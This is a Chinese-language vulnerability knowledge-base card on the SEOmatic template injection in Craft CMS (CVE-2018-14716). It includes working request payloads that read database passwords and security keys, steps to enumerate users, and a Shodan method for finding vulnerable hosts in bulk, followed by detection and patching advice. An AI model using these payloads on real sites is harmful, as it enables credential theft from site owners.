---
id: web-generic-ssti-craft-cms-seomatic-canonicalurl-twig-path-craft-config-get-read
title: Craft CMS SEOmatic ≤3.1.3 canonicalUrl 默认 Twig 模板 SSTI（CVE-2018-14716）：无匹配条目的 URL 路径中的 Twig 被求值并回显在 Link canonical 头，Twig 2 _self 失效后用 craft.config.get + User-Agent|slice 拆参读 config/db.php
type: scenario
domain: web
path: web/generic/ssti
technique: craft-cms-seomatic-canonicalurl-path-twig-ssti-craft-config-read
tags:
- ssti
- php
- twig
- craftcms
- seomatic
- canonical-url
- config-leak
- twig2
- cve-2018-14716
cve:
- CVE-2018-14716
affected_versions: SEOmatic <= 3.1.3（原文标题版本；修复于 3.1.4）
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1443
  verified_at: '2026-12-20T22:36:25+08:00'
  notes: '已对照原文与图01/05/09/13核对：图01 /api/foo{{2*8}}bar/ 404 响应 Link canonical 回显 16 且 X-Powered-By: Craft CMS；图05 {{_self}} 输出 __string_template__ 字符串证明 Twig 2；图09 路径内引号被 HTML 编码为 &#039; 致字面量失败；图13 UA=password db + slice(0,8)/(9,2)+craft.config.get 读 db 密码成功；SEOmatic canonicalUrl 默认 Twig 及无匹配条目才回退全局设置的成因、时间线（3.1.4 修复）均与原文一致。affected_versions 与原文标题『版本<= 3.1.3』及正文 3.1.4 修复表述一致，保留原值无需 set-versions。CVE-2018-14716 保留。'
url: /docs/web/generic/ssti/web-generic-ssti-craft-cms-seomatic-canonicalurl-twig-path-craft-config-get-read/
draft: false
kb_aliases:
- CVE-2018-14716
- Craft CMS SSTI
- SEOmatic SSTI
- canonicalUrl Twig 注入
- Link canonical 头回显
- craft.config.get 读配置
- craft.request.getUserAgent slice 传参
- Twig 2 _self 字符串
---

## 一句话结论

Craft CMS 的 SEOmatic 插件 ≤3.1.3 把默认 `canonicalUrl` 设置当 Twig 模板渲染（默认值 `{{craft.app.request.pathInfo | striptags}}`）；当请求的 URL 没有匹配任何 entry / category / product 时，插件回退到该全局默认设置，用户可控 URL 路径里的 Twig 表达式会被执行并输出到响应 `Link: <...>; rel='canonical'` 头（CVE-2018-14716）。Twig 2 下 `_self` 已是字符串、Twig 1.x 的 `_self.env` RCE 链失效；改为调用 Craft 模板暴露的对象 `craft.config.get(name, file)` 读取 `config/*.php`（如 db.php）泄露数据库口令/securityKey，并用 `craft.request.getUserAgent()|slice(...)` + `{% set %}` 把请求头拆成参数值，绕过 URL 路径中引号被 HTML 编码的限制。

## 原理

- **注入点**：SEOmatic 为页面生成 canonical URL，默认设置是 Twig 代码 `{{craft.app.request.pathInfo | striptags}}`。对没有对应 entry/category/product 的 URL（原文测试 URL 返回 404，但仍带 `Link` 头），插件使用全局默认设置并把请求路径内容作为模板处理，路径里的 `{{...}}` 被 Twig 求值后回显在 `Link: <...>; rel='canonical'` 的尖括号内。
- **探测与识别**：`POST /api/foo{{2*8}}bar/` 得到的 `Link` 为 `</api/foo16bar/...>; rel='canonical'`，证明路径被模板引擎执行；响应头 `X-Powered-By: Craft CMS` 识别 CMS。再发 `{{ _self }}` 得到 `__string_template__...` 字符串，说明是 Twig 2.x（`_self` 不再是对象），Twig 1.x 的 `_self.env.registerUndefinedFilterCallback("exec") + getFilter("id")` RCE 链不可用；tplmap 也不支持 Twig（4 类能力全为 x）。
- **Craft 模板对象**：Craft 在模板中暴露 `craft.*` 服务对象——`craft.sections.getEditableSections()` 返回 SectionModel 数组（路径里直接输出得到 `Array`）、`craft.config.get(setting, file)` 读取 `config/<file>.php` 的配置项（db.php 含 driver/server/user/password/database/schema/tablePrefix/port，general 等含 securityKey/adminEmail/adminUrl）、`craft.users` 可遍历用户、`craft.request.getUserAgent()` 返回 User-Agent 头。
- **HTML 编码限制**：直接在路径里写带引号的表达式（如 `{{craft.config.get('password','db')}}`，路径中 `%27` 解码为 `'`）时，输出会把单引号等字符转成 HTML 实体（`&#039;`），Twig 不能按字符串字面量解析这段代码，请求拿不到配置值。
- **绕过：用请求头 + slice 拆参数**：把两个字符串参数放到 User-Agent 头（`User-Agent: password db`，请求头不经过路径的 HTML 编码），模板里用 `{% set dummy = craft.request.getUserAgent()|slice(0,8)%}`、`{% set dummy2 = craft.request.getUserAgent()|slice(9,2)%}` 从 UA 切片出 `password` 与 `db`，再 `{{craft.config.get(dummy,dummy2)}}`——参数是变量而非引号字面量，表达式只剩数字与花括号即可通过。
- **为什么严重**：canonicalUrl 是「被配置成 Twig 代码、且包含攻击者可控请求路径」的模板，等于把 pathInfo 内容带入模板求值；Craft 模板层又暴露了读配置/读用户的服务对象，于是 SSTI 直接变成配置凭据泄露（db 密码、securityKey、admin 邮箱等），可用于连数据库、伪造加密/会话数据或进一步攻击。

## 触发条件

- Craft CMS 站点安装 SEOmatic 插件且版本 ≤ 3.1.3（修复版本 3.1.4）。
- 请求的 URL 在 Craft 中没有匹配的 entry / category / product，SEOmatic 回退到全局默认 canonicalUrl 设置。
- 请求路径能进入 Twig 模板处理（原文 404 响应也输出 `Link ... rel='canonical'`）。
- 攻击者能向 URL 路径写入 Twig 表达式（URL 编码即可）。

## 利用步骤

1. 识别：响应头有 `X-Powered-By: Craft CMS`；对不存在条目/分类/产品的路径发请求，观察 `Link: <...>; rel='canonical'` 是否回显路径。
2. 探测 SSTI：`/api/foo{{2*8}}bar/` → `Link` 中为 `/api/foo16bar/`。
3. 判定 Twig 版本：`{{_self}}` 输出 `__string_template__...` 字符串 → Twig 2.x；Twig 1.x 的 `_self.env` 链（registerUndefinedFilterCallback+getFilter）不可用，tplmap 不支持 Twig。
4. 探索 CMS 对象：`{{craft.sections.getEditableSections()}}` 在 `Link` 中返回 `Array`，确认可调用 `craft.*` 服务。
5. 读配置：用 `craft.config.get(name, file)` 读 `config/db.php` 等；直接写 `'password'`/`'db'` 字面量会被 HTML 编码成 `&#039;` 而失效。
6. 用请求头传参：设 `User-Agent: password db`，路径写
   `/db-password: {% set dummy = craft.request.getUserAgent()|slice(0,8)%}{% set dummy2 = craft.request.getUserAgent()|slice(9,2)%}{{craft.config.get(dummy,dummy2)}}`
   （整体 URL 编码后发送），响应 `Link` 头即回显 db 密码。
7. 批量读取：同样手法换 `user`、`server`、`database`、`port`、`schema` 等键，以及 general 配置里的 `securityKey`、`adminEmail`、`adminUrl`；用 `{% for author in craft.users %}{{author.email}}{% endfor %}` 枚举用户邮箱。
8. 扩大面：用 Shodan 查询 `X-Powered-By: Craft CMS Link` 找候选主机（原文 269 条 → 清洗 Link 头后 244 → 确认 65 个易受攻击），用同样的路径表达式批量验证。

## PoC

```text
# 1) 基础探测：路径里的 Twig 被求值并回显在 Link canonical 头
POST /api/foo{{2*8}}bar/ HTTP/1.1
Host: target
→ Link: </api/foo16bar/...>; rel='canonical'

# 2) 判定 Twig 2（_self 输出字符串模板名）
POST /api/foo%7b%7b_self%7d%7dbar/ HTTP/1.1
Host: target
→ Link: <api/foo__string_template__<hash>bar/...>; rel='canonical'

# 3) 用 UA 头切片传参读取 config/db.php 的 password
POST /db-password:%20%7b%25%20set%20dummy%20=%20craft.request.getUserAgent()|slice(0,8)%25%7d%7b%25%20set%20dummy2%20=%20craft.request.getUserAgent()|slice(9,2)%25%7d%7b%7bcraft.config.get(dummy,dummy2)%7d%7d HTTP/1.1
Host: target
User-Agent: password db
→ Link: <db-password: <db_password_value>>; rel='canonical'
```

原文用同一手法依次读出 `db-user`、`db-password`、`db-server`（localhost）、`db-instance`、`db-port`（3306）、`db-schema`、`securityKey`、`admin-email`、`admin-url`。

## 变体与关联

- 同引擎旧链：[[web-generic-ssti-twig-1x-self-env-registerundefinedfiltercallback-rce]]（Twig 1.x `_self.env` 回调 RCE；Twig 2 下 `_self` 变字符串而失效，本卡是其替代数据外带路线）。
- Twig 2 回调/对象路线（无 Craft 对象时）：[[web-generic-ssti-twig-filter-map-reduce-callback-rce]]、[[web-generic-ssti-twig-filter-built-callback-name-blacklist-bypass]]、[[web-generic-ssti-twig-symfony-app-request-filter-callback-rce]]、[[web-generic-ssti-twig-symfony-file-excerpt-arbitrary-file-read]]。
- 同 CMS 其他漏洞：Craft CMS 的 Yii 反序列化 RCE CVE-2025-32432（见 [[web-php-deserialization-craft-cms-cve-2025-32432-yii-createobject-fnstream]]）。
- 变体：其他请求头或请求数据也可作为字符串来源（如 `craft.request.getUserAgent()` 之外可读取的请求字段），配合 `slice`/`replace` 等过滤器构造任意参数；canonicalUrl 被自定义成其他含 pathInfo 的 Twig 模板时同样可注入。
- 边界：3.1.4 修复后路径内容不再被当模板执行；URL 能匹配到 entry/category/product 时走条目自身的 canonicalUrl，不触发；未装 SEOmatic 时无此 `Link` 头。Twig 2 下本链是数据泄露（配置/凭据），若目标存在可用的 Twig 2 回调 gadget 才可继续 RCE。

## 检测与防御

- 检测：`Link` 头 canonical URL 中出现未被消耗的 `{{`/`{%`、算术结果（如 16）、`__string_template__`、或 `craft.config.get`残余；请求路径含 `{{`、`{%`、`craft.`、`slice(` 等模式；`X-Powered-By: Craft CMS` 站点对不存在资源的路径带模板表达式请求。
- 防御：升级 SEOmatic 到 3.1.4 及以上；不要把包含请求路径的数据作为 Twig 模板再次渲染；对 pathInfo 只做纯文本/URL 编码输出；限制不可信模板对 `craft.*` 服务的访问，关闭不必要的模板对象能力；WAF 拦截路径中编码后的 `{{`/`{%` 形式。
- 边界：泄露的 db 凭据/securityKey/admin 邮箱应视为高价值信息（可连库、伪造加密数据或枚举账号），需按凭据泄露处置。
